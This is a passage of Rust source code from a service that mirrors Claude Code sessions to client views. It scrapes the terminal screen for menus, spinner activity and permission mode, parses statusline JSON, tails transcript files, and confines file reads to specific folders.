            events.push(CvEvent::Reset { messages: self.page(), more: self.more_before(), meta: self.meta.clone() });
            if !self.sidechain {
                self.tasks.clear_dirty();
                self.tasks.last_sent = Some(Instant::now());
                events.push(CvEvent::Tasks { tasks: self.tasks.list() });
            }
        } else {
            events.extend(evs);
            if meta_changed {
                events.push(CvEvent::Meta { meta: self.meta.clone() });
            }
            events.extend(self.tasks_event(false));
        }
        events
    }

    /// The task list when it changed (at most every `TASKS_EVERY` unless `now`).
    fn tasks_event(&mut self, now: bool) -> Option<CvEvent> {
        if self.sidechain || !self.tasks.dirty() {
            return None;
        }
        if !now && self.tasks.last_sent.is_some_and(|t| t.elapsed() < TASKS_EVERY) {
            return None;
        }
        self.tasks.clear_dirty();
        self.tasks.last_sent = Some(Instant::now());
        Some(CvEvent::Tasks { tasks: self.tasks.list() })
    }

    /// The prompt on the screen with what the transcript and hooks know about it.
    /// Whether the clients hear of the dialog now. The CLI draws it and calls its hook at the same time:
    /// one that does not say yet what it is about is told a moment later, when it does, so that a
    /// card is drawn once. (Answers and keys go by `prompt`, which is never held back.)
    fn news(&mut self, changed: bool) -> bool {
        let known = self.prompt.as_ref().is_none_or(|p| match p.kind.as_deref() {
            Some("permission") => p.tool.is_some() || p.cut == Some(true),
            Some("question") => p.question.is_some(),
            Some("plan") => p.plan.is_some(),
            _ => true,
        });
        let hold = !known && self.asks.age(Instant::now()) < HOOK_LATE;
        let tell = (changed || self.held) && !hold;
        self.held = hold && (changed || self.held);
        tell
    }

    fn enrich(&self, p: Option<CvPrompt>) -> Option<CvPrompt> {
        let mut p = p?;
        let mut kind = cv_screen::classify(&p);
        let call = |tool: &str| self.asking.iter().rev().find(|(_, name, input)| name == tool && cv_ask::about(&p, name, input));
        let asked = call("AskUserQuestion").map(|(id, _, input)| (id.as_str(), input)).or_else(|| self.asks.question(&p));
        if let Some((id, input)) = asked {
            kind = "question";
            p.question = Some(question_of(id, input));
        } else if cv_ask::about(&p, "ExitPlanMode", &Value::Null) {
            kind = "plan";
            // The call the hook announced; the transcript may still end with an older one.
            let hook = self.asks.plan();
            let written =
                |id: Option<&str>| self.asking.iter().rev().find(|(i, name, _)| name == "ExitPlanMode" && id.is_none_or(|id| id == i));
            p.plan = match hook {
                Some((_, Some(text))) => Some(text.to_string()),
                Some((id, None)) => written(id).and_then(|c| c.2["plan"].as_str()).map(str::to_string),
                None => written(None).and_then(|c| c.2["plan"].as_str()).map(str::to_string),
            };
        }
        if kind == "permission" {
            let (tool, cut) = self.asks.tool();
            p.cut = (cut || tool.is_none() && p.cut == Some(true)).then_some(true);
            p.tool = tool;
        } else {
            p.cut = None;
        }
        if kind != "question" {
            // Only a question's options are described; elsewhere the next row is the label's own end.
            for o in &mut p.options {
                if let Some(d) = o.description.take() {
                    o.label = format!("{}\n{d}", o.label);
                    o.text = o.text.or_else(|| cv_screen::wants_text(&o.label.replace('\n', " ")).then_some(true));
                }
            }
        }
        p.kind = Some(kind.into());
        p.id = Some(self.asks.id(&p));
        Some(p)
    }
}

/// AskUserQuestion's input → the question sheet.
fn question_of(tool_use_id: &str, input: &Value) -> CvQuestion {
    let str_of = |v: &Value| v.as_str().unwrap_or("").to_string();
    CvQuestion {
        questions: input["questions"]
            .as_array()
            .into_iter()
            .flatten()
            .map(|q| CvQuestionItem {
                question: str_of(&q["question"]),
                header: str_of(&q["header"]),
                multi_select: q["multiSelect"].as_bool().unwrap_or(false),
                options: q["options"]
                    .as_array()
                    .into_iter()
                    .flatten()
                    .map(|o| CvQuestionOption { label: str_of(&o["label"]), description: str_of(&o["description"]) })
                    .collect(),
            })
            .collect(),
        tab: None,
        tool_use_id: Some(tool_use_id.to_string()),
    }
}

/// Claude Code's statusline input → meta. Returns whether anything but the durations changed.
fn apply_status(meta: &mut CvMeta, v: &Value) -> bool {
    let before = meta.clone();
    let st = |p: &str| v.pointer(p).and_then(Value::as_str).filter(|s| !s.is_empty()).map(str::to_string);
    let num = |p: &str| v.pointer(p).and_then(Value::as_u64);
    if let Some(m) = st("/model/id") {
        meta.model = Some(m);
    }
    meta.context_window = num("/context_window/context_window_size").or(meta.context_window);
    if let Some(p) = v.pointer("/context_window/used_percentage").and_then(Value::as_f64) {
        meta.context_pct = Some(p as f32);
    }
    if let Some(u) = v.pointer("/context_window/current_usage").filter(|u| u.is_object()) {
        let n = |k: &str| u[k].as_u64().unwrap_or(0);
        let total = n("input_tokens") + n("cache_read_input_tokens") + n("cache_creation_input_tokens");
        if total > 0 {
            meta.context_tokens = Some(total);
        }
    }
    meta.cost_usd = v.pointer("/cost/total_cost_usd").and_then(Value::as_f64).or(meta.cost_usd);
    meta.duration_ms = num("/cost/total_duration_ms").or(meta.duration_ms);
    meta.api_duration_ms = num("/cost/total_api_duration_ms").or(meta.api_duration_ms);
    meta.lines_added = num("/cost/total_lines_added").or(meta.lines_added);
    meta.lines_removed = num("/cost/total_lines_removed").or(meta.lines_removed);
    if let Some(f) = v["fast_mode"].as_bool() {
        meta.fast = Some(f);
    }
    if let Some(t) = v.pointer("/thinking/enabled").and_then(Value::as_bool) {
        meta.thinking = Some(t);
    }
    meta.output_style = st("/output_style/name").or(meta.output_style.take());
    meta.session_name = st("/session_name").or(meta.session_name.take());
    meta.version = st("/version").or(meta.version.take());
    if let Some(w) = v.get("worktree").filter(|w| w.is_object()) {
        meta.worktree = Some(CvWorktree {
            name: w["name"].as_str().unwrap_or("").into(),
            path: w["path"].as_str().unwrap_or("").into(),
            branch: w["branch"].as_str().map(str::to_string),
            original_cwd: w["original_cwd"].as_str().map(str::to_string),
        });
    }
    if let Some(n) = num("/pr/number") {
        meta.pr = Some(CvPr { number: n as u32, url: st("/pr/url").unwrap_or_default(), state: st("/pr/review_state") });
    }
    if let Some(d) = v.pointer("/workspace/added_dirs").and_then(Value::as_array) {
        meta.added_dirs = d.iter().filter_map(|x| x.as_str().map(str::to_string)).collect();
    }
    // The session's running time grows with every call: alone it is not worth an update.
    let mut cmp = meta.clone();
    (cmp.duration_ms, cmp.api_duration_ms) = (before.duration_ms, before.api_duration_ms);
    cmp != before
}

// ───────────── the menu on the screen ─────────────

fn menu_line(line: &str) -> Option<(bool, String, String)> {
    let t = line.trim().trim_matches('│').trim();
    // Gemini points with a `●`, always inside a box; without one that is a bullet in someone's text.
    let boxed = line.trim_start().starts_with('│');
    let pointer = t.strip_prefix(['❯', '›', '>']).or_else(|| if boxed { t.strip_prefix('●') } else { None });
    let (selected, rest) = match pointer {
        Some(r) => (true, r.trim_start()),
        None => (false, t),
    };
    let (num, label) = rest.split_once(". ")?;
    if num.is_empty() || num.len() > 2 || !num.chars().all(|c| c.is_ascii_digit()) {
        return None;
    }
    Some((selected, num.to_string(), label.trim().trim_end_matches('│').trim().to_string()))
}

fn is_rule(t: &str) -> bool {
    t.chars().count() >= 3 && t.chars().all(|c| "─━═╌╍┄┅┈┉-_".contains(c))
}

fn is_border(l: &str) -> bool {
    let t = l.trim();
    t.is_empty() || t.chars().all(|c| "─━═╌╍┄┅┈┉│┃╭╮╰╯┌┐└┘├┤ -".contains(c))
}

/// So many rows one option may take besides its first.
const OPTION_ROWS: usize = 12;

/// The numbered menu at the bottom of the screen (permission, question, plan, `/model`, …).
/// Only menus with a `❯` pointer count, so a numbered list in the assistant's output is not one.
/// One row is highlighted, not each (`> 1. … > 2. …` is a quote), and a menu takes the place of the
/// input field: with one below it, it is a message that was sent (`› 1. …`), shown above.
pub fn detect_prompt(screen: &str) -> Option<CvPrompt> {
    let lines: Vec<&str> = screen.lines().collect();
    let last = lines.iter().rposition(|l| !is_border(l))?;
    let from = last.saturating_sub(48);
    // The last run of consecutive menu lines.
    let mut end = None;
    for i in (from..=last).rev() {
        if menu_line(lines[i]).is_some() {
            end = Some(i);
            break;
        }
    }
    let end = end?;
    let mut start = end;
    // An option may go on for several rows, set in under its first word (a long command it would
    // always allow, a description).
    let goes_on = |l: &str| l.starts_with("   ") && !is_border(l);
    while start > from {
        let set_in = lines[from..start].iter().rev().take(OPTION_ROWS).take_while(|l| menu_line(l).is_none() && goes_on(l)).count();
        if start - set_in == from || menu_line(lines[start - set_in - 1]).is_none() {
            break;
        }
        start -= set_in + 1;
    }
    let more = |o: &mut CvOption, l: &str| {
        let d = l.trim().trim_matches('│').trim();
        o.description = Some(o.description.take().map_or_else(|| d.to_string(), |p| format!("{p}\n{d}")));
    };
    let mut options: Vec<CvOption> = vec![];
    // The numbers stand under each other.
    let mut column = None;
    for l in &lines[start..=end] {
        // (A row of an option's own words can look like an option: "… for: echo a" / "3. No".)
        let at = l.chars().position(|c| c.is_ascii_digit()).unwrap_or(0);
        let first = *column.get_or_insert(at);
        if let Some((selected, n, label)) = menu_line(l).filter(|m| at <= first && m.1 == (options.len() + 1).to_string()) {
            let (checked, label) = cv_screen::checkbox(&label);
            let text = cv_screen::wants_text(&label).then_some(true);
            options.push(CvOption { n, label, selected, checked, text, ..Default::default() });
        } else if let Some(o) = options.last_mut() {
            // An indented line between options describes the one above.
            more(o, l);
        }
    }
    // The last option's lines end at the blank one before the footer.
    let mut foot = end + 1;
    for l in
        lines[end + 1..=last].iter().take(OPTION_ROWS).take_while(|l| l.starts_with("    ") && !is_border(l) && !cv_screen::input_field(l))
    {
        if let Some(o) = options.last_mut() {
            more(o, l);
        }
        foot += 1;
    }
    // Set in like the menu, the field is the dialog's own (Codex: notes to an answer).
    let pointer = lines[start..=end].iter().find(|l| menu_line(l).is_some_and(|m| m.0)).map_or(0, |l| l.len() - l.trim_start().len());
    let own = |l: &str| pointer >= 2 && l.len() - l.trim_start().len() == pointer;
    let typed = lines[end + 1..=last].iter().any(|l| cv_screen::input_field(l) && !own(l));
    if options.len() < 2 || options.iter().filter(|o| o.selected).count() != 1 || options[0].n != "1" || typed {
        return None;
    }
    // Only the footer (hints) may follow the options.
    if lines[foot..=last].iter().filter(|l| !is_border(l)).count() > 3 {
        return None;
    }
    // A dialog taller than the screen says so at its foot ("↑ 41 more lines"): this is its end only.
    let mut cut = lines[end + 1..=last].iter().any(|l| l.trim_start().starts_with('↑') && l.contains("more line")).then_some(true);
    // The question: the lines above the options, up to the nearest solid rule (the box's top
    // edge). Blank lines inside are kept. A dashed box holds the command or diff itself: it is
    // kept between ``` lines, and reading goes on above it.
    let mut title: Vec<String> = vec![];
    let (mut read, mut whole) = (0, false);
    for l in lines[..start].iter().rev().take(60) {
        read += 1;
        let t = l.trim().trim_matches('│').trim();
        if t.is_empty() {
            if !title.is_empty() {
                title.push(String::new());
            }
            continue;
        }
        if t.chars().count() >= 3 && t.chars().all(|c| "╌╍┄┅┈┉".contains(c)) {
            title.push("```".into());
            continue;
        }
        if is_rule(t) || is_border(l) {
            if title.is_empty() {
                continue;
            }
            whole = true;
            break;
        }
        title.push(t.to_string());
        if title.len() >= 48 {
            break;
        }
    }
    // Reading stopped before the box did: its first lines are missing.
    if !whole && lines[..start - read].last().is_some_and(|l| !is_border(l) && !is_rule(l.trim().trim_matches('│').trim())) {
        cut = Some(true);
    }
    while title.last().is_some_and(|l| l.is_empty()) {
        title.pop();
    }
    title.reverse();
    while title.first().is_some_and(|l| l.is_empty()) {
        title.remove(0);
    }
    if title.iter().filter(|l| *l == "```").count() % 2 == 1 {
        // Cut off at the top: the opening fence is missing.
        title.insert(0, "```".into());
    }
    Some(CvPrompt { title: title.join("\n"), options, cut, ..Default::default() })
}

/// "✶ Roosting… (12s · esc to interrupt)" → the status text, while the CLI is busy. With a
/// statusline the CLI leaves out "esc to interrupt": the spinner glyph and "…" are enough.
pub fn detect_activity(screen: &str) -> Option<String> {
    cv_screen::spinner(screen)
}

/// What of a spinner line the clients show: the word ("Pondering" of "✻ Pondering… (12s · ↓ 1.2k
/// tokens)"), like `activityWord` in packages/app/src/components/claude/transcriptData.ts.
fn activity_key(line: Option<&str>) -> Option<String> {
    let t = line?.trim_start_matches(|c: char| !c.is_alphanumeric()).trim();
    if !t.contains('…') && t.contains("esc to interrupt") {
        return Some(String::new());
    }
    let t = match (t.ends_with(')'), t.find(" (").or_else(|| t.find('('))) {
        (true, Some(i)) => &t[..i],
        _ => t,
    };
    Some(t.trim_end().trim_end_matches(['…', '.']).trim().to_string())
}

/// The permission mode shown in the CLI's footer ("⏸ plan mode on", "⏵⏵ accept edits on", …).
pub fn detect_mode(screen: &str) -> Option<&'static str> {
    let tail: Vec<&str> = screen.lines().rev().take(8).collect();
    let has = |needle: &str| tail.iter().any(|l| l.to_lowercase().contains(needle));
    if has("plan mode on") {
        Some("plan")
    } else if has("accept edits on") {
        Some("acceptEdits")
    } else if has("bypass permissions on") {
        Some("bypassPermissions")
    } else if has("auto mode on") {
        Some("auto")
    } else if has("don't ask on") || has("don\u{2019}t ask on") || has("dontask mode on") {
        Some("dontAsk")
    } else if has("manual mode on") || has("? for shortcuts") || has("shift+tab to cycle") {
        Some("default")
    } else {
        None
    }
}

// ───────────── slash commands, files ─────────────

/// Claude's config folder as this service sees it. (An agent can have another: `Core::claude_dir_of`.)
pub fn claude_dir() -> Option<PathBuf> {
    std::env::var_os("CLAUDE_CONFIG_DIR").map(PathBuf::from).or_else(|| dirs::home_dir().map(|h| h.join(".claude")))
}

/// The config folder a transcript lies in (`<config>/projects/<folder>/<id>.jsonl`).
fn config_of(transcript: &Path) -> Option<PathBuf> {
    transcript.ancestors().find(|a| a.file_name().is_some_and(|n| n == "projects"))?.parent().map(Path::to_path_buf)
}

/// The file is inside one of these folders (after resolving links).
fn is_in(dirs: &[PathBuf], p: &Path) -> bool {
    let Ok(p) = p.canonicalize() else { return false };
    dirs.iter().filter_map(|d| d.canonicalize().ok()).any(|d| p.starts_with(d))
}

/// Where `cv_file` / `cv_task_output` may read: Claude's session, plan and task folders, the
/// CLI's temp folders (`<tmp>/claude-*`) and Markdown files of the project (a plans folder there).
struct ReadRoots {
    dirs: Vec<PathBuf>,
    temps: Vec<PathBuf>,
    project: Option<PathBuf>,
}

fn read_roots(config: &[PathBuf], cwd: Option<&str>) -> ReadRoots {
    let canon = |p: PathBuf| p.canonicalize().ok();
    ReadRoots {
        dirs: config.iter().flat_map(|c| ["projects", "plans", "tasks"].map(|d| c.join(d))).filter_map(canon).collect(),
        temps: [std::env::temp_dir(), PathBuf::from("/tmp")].into_iter().filter_map(canon).collect(),
        project: cwd.filter(|c| !c.is_empty()).map(PathBuf::from).and_then(canon),
    }
}

/// `path` resolved (symlinks too) when it is a regular file inside the roots; `None` otherwise.
fn confined(path: &Path, r: &ReadRoots) -> Option<PathBuf> {
    if !path.is_absolute() {
        return None;
    }
    let real = path.canonicalize().ok()?;
    if !std::fs::metadata(&real).ok()?.is_file() {
        return None;
    }
    let in_temp = r.temps.iter().any(|t| {
        real.strip_prefix(t)
            .ok()
            .and_then(|rest| rest.components().next())
            .is_some_and(|c| c.as_os_str().to_string_lossy().starts_with("claude-"))
    });
    let in_project = r.project.as_ref().is_some_and(|p| real.starts_with(p)) && real.extension().is_some_and(|e| e == "md");
    (r.dirs.iter().any(|d| real.starts_with(d)) || in_temp || in_project).then_some(real)
}

/// A text file, at most `max` bytes: its end (`tail`) or its start.
fn read_text(path: &Path, max: u64, tail: bool) -> Result<CvTextResult, ApiError> {
    // Check before opening: opening a FIFO would block.
    let meta = std::fs::metadata(path).map_err(|_| err(ErrorCode::NotFound, "the file is gone"))?;
    if !meta.is_file() {
        return Err(err(ErrorCode::BadRequest, "not a file"));
    }
    let mut f = std::fs::File::open(path).map_err(|_| err(ErrorCode::NotFound, "the file is gone"))?;
    let size = meta.len();
    let start = if tail { size.saturating_sub(max) } else { 0 };
    f.seek(SeekFrom::Start(start)).map_err(|e| err(ErrorCode::Internal, e.to_string()))?;
    let mut buf = vec![];
    f.take(max).read_to_end(&mut buf).map_err(|e| err(ErrorCode::Internal, e.to_string()))?;
    let text = strip_ansi(&String::from_utf8_lossy(&buf));
    // Cut at a whole line where the read started in the middle.
    let text = match text.split_once('\n') {
        Some((_, rest)) if start > 0 && !rest.is_empty() => rest.to_string(),
        _ => text,
    };
    Ok(CvTextResult { text, truncated: size > max, size })
}

/// Skills listed in the first part of a transcript (up to `upto`, at most 2 MB).
fn head_skills(f: &mut std::fs::File, upto: u64) -> Vec<(String, String)> {
    let mut buf = vec![];
    if f.seek(SeekFrom::Start(0)).is_err() || f.take(upto.min(2 << 20)).read_to_end(&mut buf).is_err() {
        return vec![];
    }
    buf.split(|b| *b == b'\n')
        .filter(|l| l.windows(13).any(|w| w == b"skill_listing"))
        .filter_map(|l| serde_json::from_slice::<Value>(l).ok())
        .flat_map(|v| parse_line_in(&v, 0, false).skills)
        .collect()
}

fn project_dir_name(cwd: &str) -> String {
    cwd.chars().map(|c| if c.is_ascii_alphanumeric() { c } else { '-' }).collect()
}

/// Files below `root` for `@`: git's list when it is a repository, else a bounded walk.
fn list_files(root: &Path) -> Vec<String> {
    if let Ok(out) = crate::limits::original(&mut std::process::Command::new("git"))
        .args(["ls-files", "--cached", "--others", "--exclude-standard", "-z"])
        .current_dir(root)
        .stdin(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .output()
        && out.status.success()
        && !out.stdout.is_empty()
    {
        return out
            .stdout
            .split(|b| *b == 0)
            .filter(|s| !s.is_empty())
            .take(60_000)
            .map(|s| String::from_utf8_lossy(s).into_owned())
            .collect();
    }
    let mut out = vec![];
    let mut stack = vec![(root.to_path_buf(), 0usize)];
    while let Some((dir, depth)) = stack.pop() {
        let Ok(rd) = std::fs::read_dir(&dir) else { continue };
        for e in rd.flatten() {
            let name = e.file_name().to_string_lossy().into_owned();
            if name.starts_with('.') || matches!(name.as_str(), "node_modules" | "target" | "dist" | "build" | "__pycache__") {
                continue;
            }
            let p = e.path();
            if p.is_dir() {
                if depth < 6 {
                    stack.push((p, depth + 1));
                }
            } else if let Ok(rel) = p.strip_prefix(root) {
                out.push(rel.to_string_lossy().into_owned());
            }
            if out.len() >= 30_000 {
                return out;
            }
        }
    }
    out
}

pub fn match_files(files: &[String], query: &str, limit: usize) -> Vec<String> {
    let q = query.to_lowercase();
    let mut scored: Vec<(i32, &String)> = files
        .iter()
        .filter_map(|f| {
            let l = f.to_lowercase();
            if q.is_empty() {
                return Some((-(f.matches('/').count() as i32), f));
            }
            let base = l.rsplit('/').next().unwrap_or(&l);
            if base.starts_with(&q) {
                Some((1000 - l.len() as i32, f))
            } else if base.contains(&q) {
                Some((800 - l.len() as i32, f))
            } else if l.contains(&q) {
                Some((500 - l.len() as i32, f))
            } else {
                // characters in order
                let mut it = l.chars();
                q.chars().all(|c| it.any(|x| x == c)).then_some((100 - l.len() as i32, f))
            }
        })
        .collect();
    scored.sort_by(|a, b| b.0.cmp(&a.0).then(a.1.cmp(b.1)));
    scored.into_iter().take(limit).map(|(_, f)| f.clone()).collect()
}

fn safe_name(name: &str) -> String {
    let base = name.rsplit(['/', '\\']).next().unwrap_or("file");
    let cleaned: String =
        base.chars().map(|c| if c.is_ascii_alphanumeric() || c == '.' || c == '-' || c == '_' { c } else { '_' }).collect();
    let cleaned = cleaned.trim_start_matches('.');
    let cleaned: String = cleaned.chars().take(80).collect();
    if cleaned.is_empty() { "file".into() } else { cleaned }
}

const UPLOAD_EXT: &[&str] = &["png", "jpg", "jpeg", "gif", "webp", "heic", "heif", "bmp", "pdf", "txt", "md"];

// ───────────── Core glue ─────────────

impl Core {
    fn cv_tail(&self, sid: &Id) -> Arc<Tail> {
        self.cv
            .tails
            .lock()
            .entry(sid.clone())
            .or_insert_with(|| {
                let st = TailState { meta: CvMeta { actions: Some(true), ..Default::default() }, ..Default::default() };
                Arc::new(Tail { tx: broadcast::channel(512).0, st: Mutex::new(st), agents: AtomicU32::new(0) })
            })
            .clone()
    }

    /// The config folder this agent's Claude works with: its profile can name one, or the login shell (the
    /// service itself does not run in that).
    fn claude_dir_of(&self, sid: &Id) -> Option<PathBuf> {
        const KEY: &str = "CLAUDE_CONFIG_DIR";
        let set = |v: Option<&String>| v.map(PathBuf::from).filter(|p| p.is_absolute());
        self.read(|s| {
            let profile = &s.sessions.get(sid)?.profile_id;
            set(s.profiles.iter().find(|p| &p.id == profile)?.env.get(KEY))
        })
        .or_else(|| set(self.env.vars.get(KEY)))
        .or_else(claude_dir)
    }

    /// Where this agent's files may lie: its own config folder and the usual one.
    fn claude_dirs(&self, sid: &Id) -> Vec<PathBuf> {
        let (own, usual) = (self.claude_dir_of(sid), claude_dir());
        let other = usual.filter(|u| Some(u) != own.as_ref());
        own.into_iter().chain(other).collect()
    }

    /// A hook told us where the session's transcript is (it changes after `/clear` and `/resume`).
    pub fn cv_note_path(&self, sid: &Id, path: &str) {
        // Only Claude's own transcripts (`<config dir>/**/*.jsonl`): a hook payload must not point the reader elsewhere.
        if !is_in(&self.claude_dirs(sid), Path::new(path)) || Path::new(path).extension().is_none_or(|e| e != "jsonl") {
            return;
        }
        let tail = self.cv_tail(sid);
        {
            let mut st = tail.st.lock();
            if st.path.as_deref() == Some(Path::new(path)) {
                drop(st);
                self.cv_poll(sid, &tail);
                return;
            }
            st.path = Some(PathBuf::from(path));
            st.started = false;
            st.offset = 0;
        }
        self.cv_poll(sid, &tail);
    }

    fn cv_guess_path(&self, sid: &Id, tail: &Tail) {
        let mut st = tail.st.lock();
        if st.path.is_some() {
            return;
        }
        let Some((cwd, es)) = self.read(|s| s.sessions.get(sid).map(|x| (x.cwd.clone(), x.engine_session.clone()))) else { return };
        let (Some(es), Some(dir)) = (es, self.claude_dir_of(sid)) else { return };
        let p = dir.join("projects").join(project_dir_name(&cwd)).join(format!("{es}.jsonl"));
        if p.exists() {
            st.path = Some(p);
        }
    }

    /// The main transcript of a session (guessed from its Claude session id when no hook said it yet).
    fn cv_main_path(&self, sid: &Id) -> Option<PathBuf> {
        let tail = self.cv_tail(sid);
        self.cv_guess_path(sid, &tail);
        tail.st.lock().path.clone()
    }

    /// The transcript file to read: the session's, or one of its subagents'.
    fn cv_path(&self, sid: &Id, agent: Option<&str>) -> Result<PathBuf, ApiError> {
        let main = self.cv_main_path(sid).ok_or_else(|| err(ErrorCode::NotFound, "no transcript yet"))?;
        match agent {
            None => Ok(main),
            Some(a) => {
                let p = cv_tasks::subagent_path(&main, a).ok_or_else(|| err(ErrorCode::BadRequest, "not an agent id"))?;
                // A subagent that was just launched may not have written its transcript yet: the
                // stream starts empty and fills in once the file appears.
                let known = || p.with_extension("meta.json").exists() || self.cv_tail(sid).st.lock().tasks.get(a).is_some();
                if p.exists() || known() { Ok(p) } else { Err(err(ErrorCode::NotFound, "this agent has no transcript")) }
            }
        }
    }

    /// Reads new transcript lines now and tells whoever is attached.
    fn cv_poll(&self, sid: &Id, tail: &Tail) {
        if tail.tx.receiver_count() == 0 {
            return;
        }
        let mut st = tail.st.lock();
        for e in st.poll() {
            let _ = tail.tx.send(e);
        }
        let _ = sid;
    }

    /// Whether Claude is working: the spinner (seen in the last moment), or a prompt was just
    /// submitted and the spinner is not drawn yet. Never while a menu waits for the user.
    fn cv_busy(&self, sid: &Id, st: &mut TailState, spinner: bool, prompt: bool) -> bool {
        if spinner {
            st.spinner_seen = Some(Instant::now());
        }
        if prompt {
            return false;
        }
        let recent = st.spinner_seen.is_some_and(|t| t.elapsed() < Duration::from_millis(1200));
        let just_sent = self
            .read(|s| s.sessions.get(sid).map(|x| (x.status, x.status_since)))
            .is_some_and(|(status, since)| status == AgentStatus::Working && now_ms() - since < 4000);
        spinner || recent || just_sent
    }

    /// Screen state into the tail: menu, activity, busy, mode, effort. Returns (prompt changed, meta changed).
    fn cv_screen_into(&self, sid: &Id, st: &mut TailState, screen: &str) -> (bool, bool) {
        let shown = cv_ask::dialog(screen);
        st.asks.see(shown.as_ref(), Instant::now());
        let prompt = st.enrich(shown);
        let activity = detect_activity(screen);
        let busy = Some(self.cv_busy(sid, st, activity.is_some(), prompt.is_some()));
        let mut meta_changed = st.see_effort(detect_effort(screen));
        if let Some(m) = detect_mode(screen)
            && st.meta.mode.as_deref() != Some(m)
        {
            st.meta.mode = Some(m.into());
            meta_changed = true;
        }
        if st.meta.activity != activity {
            // The spinner's glyph, seconds and token counters change on every tick; clients show
            // only the word (`activityWord` in the app). A new word is news, counters ride along
            // with the next meta event (R20: one event per tick and chat re-rendered every pane).
            if activity_key(st.meta.activity.as_deref()) != activity_key(activity.as_deref()) {
                meta_changed = true;
            }
            st.meta.activity = activity;
        }
        if st.meta.busy != busy {
            st.meta.busy = busy;
            meta_changed = true;
        }
        let prompt_changed = st.prompt != prompt;
        st.prompt = prompt;
        (prompt_changed, meta_changed)
    }

    /// The loop behind every Claude view: a look about 3 times a second, and many more while a hook says
    /// that a dialog is about to be drawn (or one was drawn before its hook): a card must not wait for a tick.
    pub fn cv_watch(&self) {
        *self.cv.watcher.lock() = Some(std::thread::current());
        loop {
            let soon = self.cv_tick();
            std::thread::park_timeout(Duration::from_millis(if soon { 40 } else { 333 }));
        }
    }

    /// Once per tick: new lines, the menu / activity on the screen and the task list, for attached
    /// sessions. Returns whether something is on its way that the next look should not miss.
    fn cv_tick(&self) -> bool {
        let mut soon = false;
        let tails: Vec<(Id, Arc<Tail>)> = self.cv.tails.lock().iter().map(|(k, v)| (k.clone(), v.clone())).collect();
        for (sid, tail) in tails {
            if tail.tx.receiver_count() == 0 {
                continue;
            }
            self.cv_guess_path(&sid, &tail);
            self.cv_poll(&sid, &tail);
            let pty = self.pty(&sid).ok();
            let read = || pty.as_ref().map(|p| p.screen_text()).unwrap_or_default();
            let mut screen = read();
            if cv_ask::dialog(&screen).is_none() && tail.st.lock().prompt.is_some() {
                // Read in the middle of a redraw? A dialog that is gone takes its request with it.
                std::thread::sleep(Duration::from_millis(40));
                screen = read();
            }
            let mut st = tail.st.lock();
            let (prompt_changed, meta_changed) = self.cv_screen_into(&sid, &mut st, &screen);
            if st.news(prompt_changed) {
                let _ = tail.tx.send(CvEvent::Prompt { prompt: st.prompt.clone() });
            }
            soon |= st.held || st.asks.coming(Instant::now());
            // Subagent files: while something runs, or right after a SubagentStart hook.
            let scan_due =
                st.tasks.last_scan.is_none_or(|t| t.elapsed() > SCAN_EVERY) && (st.tasks.running() > 0 || st.tasks.last_scan.is_none());
            if scan_due && let Some(path) = st.path.clone() {
                st.tasks.scan(&path);
            }
            let running = (!st.tasks.is_empty()).then(|| st.tasks.running());
            let meta_changed = meta_changed || st.meta.tasks_running != running;
            st.meta.tasks_running = running;
            if meta_changed {
                let _ = tail.tx.send(CvEvent::Meta { meta: st.meta.clone() });
            }
            if let Some(e) = st.tasks_event(false) {
                let _ = tail.tx.send(e);
            }
        }
        // Subagent streams: new lines; dropped when nobody watches.
        let subs: Vec<((Id, String), Arc<Tail>)> = {
            let mut g = self.cv.subs.lock();
            g.retain(|_, t| t.tx.receiver_count() > 0);
            g.iter().map(|(k, v)| (k.clone(), v.clone())).collect()
        };
        for ((sid, _), tail) in subs {
            self.cv_poll(&sid, &tail);
        }
        let mut stt = self.cv.stt.lock();
        if stt.as_ref().is_some_and(|(_, used)| used.elapsed() > STT_KEEP) {
            *stt = None;
        }
        soon
    }

    /// Claude Code's statusline input: the live effort (`effort.level`, the surest source since the
    /// "◐ medium · /effort" hint is only shown now and then), context window, cost, worktree, PR…
    /// Kept even before anyone opened the Claude view (the statusline runs right at start).
    pub fn cv_status(&self, sid: &Id, payload: &Value) {
        let tail = self.cv_tail(sid);
        let mut st = tail.st.lock();
        let mut changed = apply_status(&mut st.meta, payload);
        st.status = Some(payload.clone());
        if let Some(level) = payload.pointer("/effort/level").and_then(Value::as_str)
            && let Some(level) = EFFORTS.iter().find(|e| **e == level).copied()
        {
            changed |= st.see_effort(Some(level));
        }
        if changed {
            let _ = tail.tx.send(CvEvent::Meta { meta: st.meta.clone() });
        }
    }

    /// Hooks the Claude view uses: the tool a permission prompt is about, subagent start/stop,
    /// the live subagent rows (`subagent-statusline`).
    pub fn cv_hook(&self, sid: &Id, event: &str, payload: &Value) {
        if !matches!(
            event,
            "PreToolUse"
                | "PermissionRequest"
                | "PostToolUse"
                | "PostToolUseFailure"
                | "UserPromptSubmit"
                | "Stop"
                | "SubagentStart"
                | "SubagentStop"
                | "subagent-statusline"
        ) {
            return;
        }
        let tail = self.cv_tail(sid);
        let mut st = tail.st.lock();
        let text = |k: &str| payload[k].as_str().filter(|s| !s.is_empty()).map(str::to_string);
        match event {
            "PreToolUse" => return st.asks.called(payload),
            "PermissionRequest" => {
                st.asks.requested(payload, Instant::now());
                drop(st);
                // The dialog may stand there already: say at once what it is about.
                if let Ok(pty) = self.pty(sid) {
                    self.cv_look(sid, &pty.screen_text());
                }
                if let Some(t) = &*self.cv.watcher.lock() {
                    t.unpark();
                }
                return;
            }
            "PostToolUse" | "PostToolUseFailure" => {
                return st.asks.finished(
                    text("tool_use_id").as_deref(),
                    payload["tool_name"].as_str().unwrap_or(""),
                    &payload["tool_input"],
                );
            }
            "UserPromptSubmit" | "Stop" => {
                if text("agent_id").is_none() {
                    st.asking.clear();
                }
                return st.asks.turn_over(text("agent_id").as_deref());
            }
            // Look at the subagent files on the next tick.
            "SubagentStart" => st.tasks.last_scan = None,
            "SubagentStop" => {
                if let Some(a) = text("agent_id") {
                    st.asks.turn_over(Some(&a));
                }
                st.tasks.subagent_stop(payload, now_ms())
            }
            _ => {
                if let Some(t) = payload["tasks"].as_array() {
                    st.tasks.statusline(t);
                }
            }
        }
        let running = (!st.tasks.is_empty()).then(|| st.tasks.running());
        if st.meta.tasks_running != running {
            st.meta.tasks_running = running;
            let _ = tail.tx.send(CvEvent::Meta { meta: st.meta.clone() });
        }
        if let Some(e) = st.tasks_event(event == "SubagentStop") {
            let _ = tail.tx.send(e);
        }
    }

    pub fn cv_forget(&self, sid: &Id) {
        self.cv.tails.lock().remove(sid);
